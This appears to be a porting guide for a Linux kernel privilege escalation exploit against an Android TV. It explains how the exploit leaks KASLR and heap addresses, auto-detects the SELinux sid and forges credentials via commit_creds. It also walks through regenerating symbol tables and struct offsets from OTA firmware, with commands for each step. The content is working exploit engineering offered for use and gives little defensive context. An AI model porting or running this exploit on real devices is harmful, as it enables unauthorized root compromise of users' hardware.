# Porting and self-adaptation

What adapts by itself at run time, what is per-firmware and how to regenerate it, and
what to do when "it worked yesterday".

## Adapts automatically every run (no user input)

| value | mechanism |
|---|---|
| KASLR base (`_text`) | leaked at runtime by the perf-regs sampler (sock-address + values-slot leaks) |
| heap addresses (values slot `V`, fake `f`) | leaked per run; the victim is found by the probe, never assumed |
| SELinux sid of the shell domain | `SID_AUTO`: the sampler watches this task's own `avc_*` call sites and takes the most frequent u32. **Sids are assigned per boot** — 720 and 722 were both observed on the same TV; 719 on this build is `stats_service`, which silently lands the forged cred in a domain where every privilege check fails. Never hardcode one. |
| OOB increment value | calibrated per run against the live neighbour (`counter = 0x76fcc (need 0x76f68)`) |
| `P_OFF` (payload offset in the skb) | `44` compiled-in default, recalibratable with `--skbprobe` |
| victim fd validity | probe + `VFD_GUARD` (a closed fd would make the trigger a silent EBADF no-op) |

## Per-firmware-build (must be regenerated; running with wrong values = oops)

* the two symbol tables (`ro_syms.h`, `text_syms.h`)
* the offsets block in `exploit.c` (key symbols + struct offsets)
* the `TARGET_KERNEL_RELEASE` fingerprint string

The binary **refuses to run** on a kernel whose `uname().release` does not match
`TARGET_KERNEL_RELEASE` unless `--force` is passed — the fingerprint is the difference
between "wrong domain, confusing failure" and "instant reboot of the TV".

## Regeneration procedure for a new firmware build

```sh
# 1. unpack the OTA payload and extract the kernel
payload-dumper-go payload.bin -o out            # -> out/boot.img
# boot.img: magic "ANDROID!", kernel_size at offset 8, kernel data after the header
python3 - <<'EOF'
import struct
d = open("out/boot.img","rb").read()
ks = struct.unpack_from("<Q", d, 8)[0]
open("kernel.raw","wb").write(d[4096:4096+ks])   # header page = 4096 on this build
EOF
# 2. rebuild the symbol table
vmlinux-to-elf kernel.raw vmlinux.elf
# 3. regenerate the tables and update the fingerprint
python3 tools/gen_syms.py vmlinux.elf .
#    then update the offsets block in exploit.c from the new ELF:
aarch64-linux-gnu-nm vmlinux.elf | egrep " (commit_creds|sk_free|netlink_sock_destruct_work|sock_def_readable)$"
#    ...and struct offsets from the config-matched DWARF (pahole -C sock / -C cred)
#    ...and TARGET_KERNEL_RELEASE from `uname -r` on the device
# 4. sanity: verify the chain assumptions before a live attempt
adb shell 'cat /proc/sys/kernel/perf_event_paranoid'   # needs <= 1 (-1 here)
adb shell 'cat /proc/sys/kernel/perf_event_mlock_kb'   # bounds NR_SIBLINGS
adb shell 'uname -r'
./build.sh exploit-newdevice
adb push exploit-newdevice ... && adb shell '.../exploit-newdevice --dry'     # fingerprint + leak only
adb shell '.../exploit-newdevice --probe-only'      # geometry probe, no trigger
```

`--dry` and `--probe-only` exist precisely so a port can be validated in stages without
arming anything; `--skbprobe`/`--diag-geo` recalibrate the payload placement if the
spray geometry differs (different RAM size, different boot-time slab state).

## Tolerated vs not tolerated

* **Tolerated** (auto): different KASLR, different heap layout, different sid, different
  boot-time slab state (the probe re-finds the victim each attempt), moderate perf
  counter drift (the calibration loop re-measures).
* **Same firmware, same device** (the tested configuration): works as shipped.
* **Not tolerated without regeneration**: any other kernel build (fingerprint refuses),
  a different `perf_event_mlock_kb` (lower the sibling count via `--sib-count`),
  a struct layout change (`netlink_sock.work` at `0x440` is the chain's anchor — verify
  with `sub x19,x0,#0x440` appearing right after the prologue of
  `netlink_sock_destruct_work` in the new ELF).
